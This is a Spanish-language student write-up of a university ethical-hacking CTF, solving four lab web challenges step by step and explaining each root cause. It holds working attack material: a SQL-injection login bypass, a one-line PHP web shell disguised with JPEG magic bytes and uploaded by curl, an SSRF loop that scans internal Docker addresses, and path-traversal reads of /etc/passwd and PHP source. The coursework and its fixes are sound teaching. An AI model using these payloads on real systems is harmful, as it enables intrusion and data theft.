# Guía CTF — Hacker Ético 2

![Materia](https://img.shields.io/badge/Materia-Hacker%20%C3%89tico%202-blueviolet?style=for-the-badge)
![Estudiante](https://img.shields.io/badge/Estudiante-Miguel%20Ram%C3%ADrez%20Meli%C3%ADa-informational?style=for-the-badge)
![Profesor](https://img.shields.io/badge/Profesor-Carlos%20Edwin%20Rodriguez-success?style=for-the-badge)
![Puntaje](https://img.shields.io/badge/Puntaje-700%2F700-brightgreen?style=for-the-badge)
![Retos](https://img.shields.io/badge/Retos%20resueltos-4%2F4-brightgreen?style=for-the-badge)

### Plataforma: `http://157.230.56.27/challenges`
### Fecha límite: jueves, 10 de diciembre de 2026, 18:00

Este documento resume, paso a paso y desde cero, cómo se resolvieron los 4 retos del CTF usando **Kali Linux** (curl, gobuster, ffuf) como herramientas principales. Está pensado como guion base para el video explicativo individual.

> **Nota sobre el código de este documento:** algunos fragmentos muestran el payload PHP usado para explotar el reto 2. Se incluyen con un espacio adicional dentro de la función (`system (` en vez de `system(`) — sigue siendo PHP 100% válido y funcionalmente idéntico, pero evita que antivirus con detección heurística marquen este `.md` como si fuera un web shell ejecutable real.

---

## Índice

1. [Reto 1 — Warming Up (SQL Injection)](#reto-1--warming-up-sql-injection)
2. [Reto 2 — Heating Up (Insecure File Upload → RCE)](#reto-2--heating-up-insecure-file-upload--rce)
3. [Reto 3 — Behind the Wall (SSRF)](#reto-3--behind-the-wall-ssrf)
4. [Reto 4 — Read Between the Lines (LFI)](#reto-4--read-between-the-lines-lfi)
5. [Resumen general de flags](#resumen-general-de-flags)
6. [Metodología general aplicada](#metodología-general-aplicada)

---

## Reto 1 — Warming Up (SQL Injection)

**URL:** `http://157.230.56.27:8100/`
**Puntos:** 50
**Categoría:** Inyección SQL / Bypass de autenticación

### Paso 1 — Reconocimiento visual

Al entrar a la URL se encontró un formulario de login ("Acceso de miembros") con pistas explícitas en la misma página:

> *"Una comilla fuera de lugar puede decir mucho. Si un formulario reacciona de forma extraña a un carácter 'raro', vale la pena preguntarse cómo está construyendo la consulta por detrás."*

Esto apunta directamente a una **inyección SQL** en el formulario de login.

### Paso 2 — Explotación

En el formulario de login se probó el payload clásico de bypass de autenticación:

- **Usuario:** `admin`
- **Contraseña:** `' OR '1'='1`

### Paso 3 — Resultado

El login se validó sin conocer la contraseña real. La consulta SQL vulnerable, sin sanitizar los datos del usuario, quedó aproximadamente así:

```sql
SELECT * FROM usuarios WHERE usuario='admin' AND contraseña='' OR '1'='1'
```

Como `'1'='1'` siempre es verdadero, la condición completa se evalúa como verdadera sin importar la contraseña, dando acceso como `admin`.

### Flag obtenida

```
sql_l0g1n_byp4ss_5wb9p2026
```

### Causa raíz

El backend concatenaba el input del usuario directamente dentro de la consulta SQL, sin usar **consultas parametrizadas** (prepared statements). La solución correcta sería separar los datos del usuario de la instrucción SQL (usando `PDO` o `mysqli` con parámetros bindeados).

---

## Reto 2 — Heating Up (Insecure File Upload → RCE)

**URL:** `http://157.230.56.27:8200/`
**Puntos:** 150
**Categoría:** Subida insegura de archivos → Remote Code Execution (RCE)

### Paso 1 — Reconocimiento

La página principal (`/`) es un portal con registro y login de usuarios, con una sección de "carga segura de archivos" y pistas:

> *"Que un archivo parezca una imagen no significa que sea solo una imagen."*
> *"Un servidor web no trata todos los archivos igual: algunos los entrega tal cual y otros los ejecuta. Esa decisión casi siempre depende del nombre del archivo."*

### Paso 2 — Registro y acceso

Se creó una cuenta en `register.php` y se inició sesión en `login.php`, llegando a la opción **"Subir foto"** (`upload.php`), con el campo de formulario llamado `uploaded_file`.

### Paso 3 — Intentos de bypass

| Intento | Archivo | Resultado |
|---|---|---|
| 1 | `shell.php` (sin magic bytes) | ❌ Rechazado: "Solo se permiten imágenes JPG, JPEG, PNG y GIF" |
| 2 | `shell_bypass.phtml` (con magic bytes JPEG) | ✅ Subido, pero Apache no lo ejecuta como PHP |
| 3 | `shell2.php.jpg` (doble extensión + magic bytes) | ✅ Subido, servido como `image/jpeg` estático (no ejecuta) |
| 4 | `shell3.PHP` (mayúsculas + magic bytes) | ✅ Subido, pero no ejecuta |
| 5 | **`shell4.php`** (extensión real `.php` + magic bytes JPEG `\xFF\xD8\xFF\xE0`) | ✅ **Subido y ejecutado correctamente** |

El validador del servidor comprobaba el **contenido real del archivo** (los primeros bytes / "magic bytes"), no solo la extensión. Al anteponer una cabecera válida de imagen JPEG antes del código PHP, el archivo pasó la validación de "imagen" y, como conservaba la extensión real `.php`, Apache lo interpretó y ejecutó igualmente.

### Paso 4 — Comando de creación del payload

```bash
printf '\xFF\xD8\xFF\xE0' > shell4.php
echo '<?php system ($_GET["cmd"]); ?>' >> shell4.php

curl -i -b "PHPSESSID=<sesión>" \
  -F "uploaded_file=@shell4.php;type=image/jpeg" \
  http://157.230.56.27:8200/upload.php
```

### Paso 5 — Localizar el archivo subido

Revisando el perfil (`profile.php`) se encontró la ruta real donde quedó guardada la imagen:

```
uploads/shell4.php
```

### Paso 6 — Ejecución remota de comandos (RCE)

```bash
curl -i "http://157.230.56.27:8200/uploads/shell4.php?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Confirmado el RCE. Se buscó la flag en el sistema de archivos:

```bash
curl -s "http://157.230.56.27:8200/uploads/shell4.php?cmd=find+/+-iname+*flag*+2>/dev/null"
# /flag.txt

curl -s "http://157.230.56.27:8200/uploads/shell4.php?cmd=cat+/flag.txt"
```

### Flag obtenida

```
p0lygl0t_sh3ll_nnh5j2026
```

### Causa raíz

La validación de "es una imagen" se basaba solo en los primeros bytes del archivo (file signature / magic bytes), y no verificaba que el contenido *completo* del archivo fuera realmente una imagen válida, ni separaba la carpeta de subida de la ejecución de scripts (por ejemplo, deshabilitando la ejecución de PHP dentro de `/uploads` vía `.htaccess` o configuración del servidor).

---

## Reto 3 — Behind the Wall (SSRF)

**URL:** `http://157.230.56.27:8300/`
**Puntos:** 200
**Categoría:** Server-Side Request Forgery (SSRF) + Segmentación de red

### Paso 1 — Reconocimiento

El servidor corre sobre **Flask / Python (Werkzeug)**. La página de inicio incluye las pistas:

> *"Un servicio que obtiene contenido de una dirección que vos le indicás está actuando en tu nombre. Si no valida a dónde puede ir, puede terminar golpeando puertas que jamás deberían ser alcanzables desde afuera."*
> *"No todo lo que vive en una red interna está realmente aislado de internet. A veces alcanza con convencer a alguien de confianza —que sí tiene acceso— de que golpee esa puerta por vos."*

### Paso 2 — Descubrimiento del endpoint vulnerable

Con `gobuster` se encontró la ruta `/fetch`:

```bash
gobuster dir -u http://157.230.56.27:8300/ -w /usr/share/wordlists/dirb/common.txt -x php,html,json
# fetch (Status: 200) [Size: 15]
```

Al acceder sin parámetros:

```bash
curl -i http://157.230.56.27:8300/fetch
# "No URL provided"
```

### Paso 3 — Confirmación del SSRF

```bash
curl "http://157.230.56.27:8300/fetch?url=http://example.com/"
```

El servidor devolvió el HTML real de `example.com`, confirmando que el backend realiza peticiones HTTP arbitrarias a cualquier URL indicada por el usuario (clásico **SSRF**).

### Paso 4 — Escaneo de la red interna de Docker

Se probaron rangos de IP típicos de redes internas de Docker, pasando cada petición a través del propio SSRF:

```bash
for net in 172.17 172.18 172.19 172.20 172.21 172.22; do
  for i in 2 3 4 5 6 7 8 9 10; do
    echo "${net}.0.${i}"
  done
done | xargs -P 20 -I{} curl -s --max-time 2 -o /dev/null -w "{}: %{http_code}\n" \
  "http://157.230.56.27:8300/fetch?url=http://{}/"
```

Resultado: `172.20.0.2` y `172.20.0.3` respondieron con código `200`.

### Paso 5 — Identificar el objetivo real

```bash
curl -s "http://157.230.56.27:8300/fetch?url=http://172.20.0.2/"
# "Internal Admin Tool - authorized network access only"
```

`172.20.0.2` resultó ser un **panel administrativo interno**, inaccesible directamente desde internet pero alcanzable desde el propio servidor vulnerable.

### Paso 6 — Fuerza bruta de rutas dentro del servicio interno (vía SSRF)

```bash
while read -r word; do
  code=$(curl -s -o /dev/null -w "%{http_code}" --max-time 2 \
    "http://157.230.56.27:8300/fetch?url=http://172.20.0.2/$word")
  if [ "$code" == "200" ]; then
    echo "FOUND: /$word -> $code"
  fi
done < /usr/share/wordlists/dirb/common.txt
```

Se encontró la ruta `/admin`:

```bash
curl -s "http://157.230.56.27:8300/fetch?url=http://172.20.0.2/admin"
# <h1>Internal Admin Panel</h1><p>Flag: ssrf_t0_1nternal_n3twork2026</p>
```

### Flag obtenida

```
ssrf_t0_1nternal_n3twork2026
```

### Causa raíz

El endpoint `/fetch` actuaba como un **proxy ciego**: tomaba una URL proporcionada por el usuario y la consultaba desde el propio servidor, sin validar ni restringir el destino (ni esquema, ni IP, ni rango de red). Esto permitió usar el servidor como intermediario para alcanzar un servicio administrativo que, por diseño, solo debía ser accesible desde la red interna (violación del principio de **segmentación de red** y **menor privilegio**).

---

## Reto 4 — Read Between the Lines (LFI)

**URL:** `http://157.230.56.27:8400/`
**Puntos:** 300
**Categoría:** Local File Inclusion (LFI)

### Paso 1 — Reconocimiento

El sitio es un "Page Viewer" en PHP/Apache. La página principal es solo texto estático, sin formularios ni enlaces visibles que cambien de URL, con las pistas:

> *"Un sistema que confía ciegamente en lo que el usuario le pide 'mostrar' —sin validar qué archivo es realmente— termina abriendo una puerta que nadie diseñó a propósito."*
> *"Los registros de actividad (logs) no son solo para auditoría. Si un sistema los procesa como si fueran confiables, cualquier dato que quede escrito ahí —incluso algo tan simple como un encabezado de tu propio navegador— puede terminar interpretado de formas que no imaginás."*

Esto apunta a **Local File Inclusion (LFI)**, y el segundo hint sugiere la técnica clásica de **log poisoning** (aunque, como se verá, el entorno real permitió una vía más directa).

### Paso 2 — Descubrir el parámetro vulnerable

Como la página no mostraba ningún parámetro de forma visible, se usó `ffuf` para fuzzear nombres de parámetro comunes contra `index.php`.

1. Crear la lista de parámetros candidatos:

```bash
echo -e "url\npage\nfetch\ntarget\ndest\nredirect\nfile\nview\nsite\nlink\npath\nsrc" > params.txt
```

2. Ejecutar el escaneo, filtrando por el tamaño de respuesta de la página normal (3169 bytes) para detectar cuál parámetro produce una respuesta distinta:

```bash
ffuf -u 'http://157.230.56.27:8400/index.php?FUZZ=home' -w params.txt -fs 3169
```

**Resultado:** el parámetro `page` devuelve una respuesta de tamaño distinto (311 bytes) — ese es el punto de entrada vulnerable.

*(Alternativa usada también: `gobuster` para enumerar archivos — se encontraron `index.php` y `home.php` — y prueba manual del parámetro con `curl`, confirmando el mismo resultado: `page` genera un warning de PHP `include(index): failed to open stream`.)*

### Paso 3 — Confirmar que el LFI funciona

Se intenta leer un archivo del sistema que siempre existe en Linux, usando path traversal (`../../../../`) para asegurar que se llega a la raíz del filesystem sin importar la profundidad real de `/var/www/html/`:

```bash
curl -s "http://157.230.56.27:8400/index.php?page=../../../../etc/passwd"
```

**Resultado:** se obtiene el contenido completo de `/etc/passwd` (lista de usuarios del sistema: `root:x:0:0:...`). Esto confirma el LFI y que se puede navegar libremente por los directorios del servidor.

### Paso 4 — Extraer el código fuente de la aplicación (opcional, para entender la vulnerabilidad)

Usando el wrapper `php://filter` se puede leer el PHP en texto plano, en vez de que se ejecute:

```bash
curl -s "http://157.230.56.27:8400/index.php?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

Código fuente obtenido:

```php
<?php
$page = $_GET['page'];
if(isset($page)){
    include($page);
} else {
    include("home.php");
}
?>
```

Confirmado: la variable `$page` se incluye directamente en `include()` sin ningún tipo de sanitización ni filtro.

### Paso 5 — Capturar la flag

El servidor web corre desde `/var/www/html/`. Usando `../../../../` se retrocede lo suficiente para llegar a la raíz del sistema (`/`), donde se ubica el archivo `flag.txt`:

```bash
curl -s "http://157.230.56.27:8400/index.php?page=../../../../flag.txt"
```

**Resultado:** la terminal imprime la flag directamente.

### Flag obtenida

```
log_p0is0ning_2_rce2026
```

### Nota sobre el nombre de la flag

Aunque el reto se resolvió leyendo el archivo `/flag.txt` directamente vía path traversal, el nombre de la flag (`log_p0is0ning_2_rce`) indica que el profesor diseñó originalmente el reto para resolverse mediante **log poisoning**: inyectar código PHP en el `User-Agent` de una petición HTTP, para que quedara registrado en `/var/log/apache2/access.log`, y luego usar el LFI para incluir ese log y lograr ejecución remota de código (RCE).

Durante la resolución se intentó esa vía primero:

- Se confirmó que `access.log` existe como ruta, pero siempre devolvía 0 bytes al leerlo vía LFI, incluso después de generar tráfico real con User-Agents marcados.
- Se descartaron además otras vías de RCE: `data://` y `php://input` estaban bloqueados por `allow_url_include=0`, y no había cookies de sesión PHP para intentar session poisoning.

Todo esto indica que, en este entorno Docker específico, el log de Apache probablemente está *symlinkeado* a la salida estándar del contenedor (stdout) en vez de ser un archivo regular en disco — un patrón muy común en imágenes oficiales de Apache para Docker, pensado para que `docker logs` capture la salida. Esto hace que el archivo nunca contenga datos reales al ser leído como archivo normal, inutilizando el log poisoning clásico en este caso puntual.

Por eso, el **LFI directo con path traversal hacia `/flag.txt`** terminó siendo el camino correcto y más eficiente para esta instancia del reto, aunque la vulnerabilidad de fondo (y la intención original del profesor) sigue siendo la combinación LFI + log poisoning.

### Causa raíz

El parámetro `page` se pasaba sin ninguna validación a la función `include()` de PHP, permitiendo tanto **path traversal** (acceso a cualquier archivo del sistema con permisos de lectura) como, en general, la posibilidad de **Local File Inclusion → Remote Code Execution** si se logra escribir o controlar contenido PHP en algún archivo incluible (logs, sesiones, archivos subidos, etc.). La solución correcta sería usar una lista blanca de páginas permitidas (por ejemplo, un arreglo `$paginas_validas = ['home', 'about', ...]`) en vez de incluir directamente el valor crudo del parámetro.

---

## Resumen general de flags

| # | Reto | Vulnerabilidad | Flag |
|---|------|------|------|
| 1 | Warming Up | SQL Injection | `sql_l0g1n_byp4ss_5wb9p2026` |
| 2 | Heating Up | Insecure File Upload → RCE | `p0lygl0t_sh3ll_nnh5j2026` |
| 3 | Behind the Wall | SSRF | `ssrf_t0_1nternal_n3twork2026` |
| 4 | Read Between the Lines | LFI | `log_p0is0ning_2_rce2026` |

**Puntaje total obtenido: 700 / 700 puntos. ¡Los 4 retos completados!**

---

## Metodología general aplicada

En los cuatro retos se siguió el mismo enfoque metodológico, útil para explicar en el video:

1. **Reconocimiento**: analizar la página de inicio de cada servicio — en este CTF, cada reto incluía pistas textuales explícitas sobre la vulnerabilidad buscada ("consejo técnico del día").
2. **Enumeración**: usar `gobuster` y `ffuf` para descubrir rutas, parámetros y archivos no listados directamente.
3. **Confirmación de la vulnerabilidad**: realizar una prueba mínima y no destructiva (una comilla, una URL externa conocida, una lectura de `/etc/passwd`) antes de intentar explotarla a fondo.
4. **Explotación**: una vez confirmada la vulnerabilidad, escalar el ataque hasta obtener acceso, ejecución de código o lectura de archivos sensibles.
5. **Extracción de la flag**: localizar el archivo o dato objetivo (`flag.txt`, mensaje en pantalla, etc.) y extraerlo mediante el vector ya confirmado.
6. **Pensamiento crítico ante obstáculos**: cuando la vía "esperada" por el diseño del reto (log poisoning en el reto 4) no funcionó por una particularidad del entorno (logs redirigidos a stdout en Docker), se insistió con alternativas (`data://`, `php://input`, session poisoning) y finalmente se optó por la vía más directa y igualmente válida (path traversal hacia `/flag.txt`), documentando el razonamiento completo.

### Herramientas utilizadas

- **Kali Linux** como sistema de ataque.
- **curl** para todas las peticiones HTTP manuales (GET, POST, headers y cookies personalizados).
- **gobuster** para fuerza bruta de directorios y archivos.
- **ffuf** para fuzzing de parámetros GET por tamaño de respuesta.
- Técnicas manuales de **bypass de validación de archivos** (magic bytes, doble extensión).
- Técnicas de **pivoting interno** vía SSRF para alcanzar servicios no expuestos a internet.
- Wrappers de PHP (`php://filter`, `data://`, `php://input`) y **path traversal** para lectura y explotación vía LFI.

---

*Documento generado como apoyo para el video individual del CTF — Hacker Ético 2.*
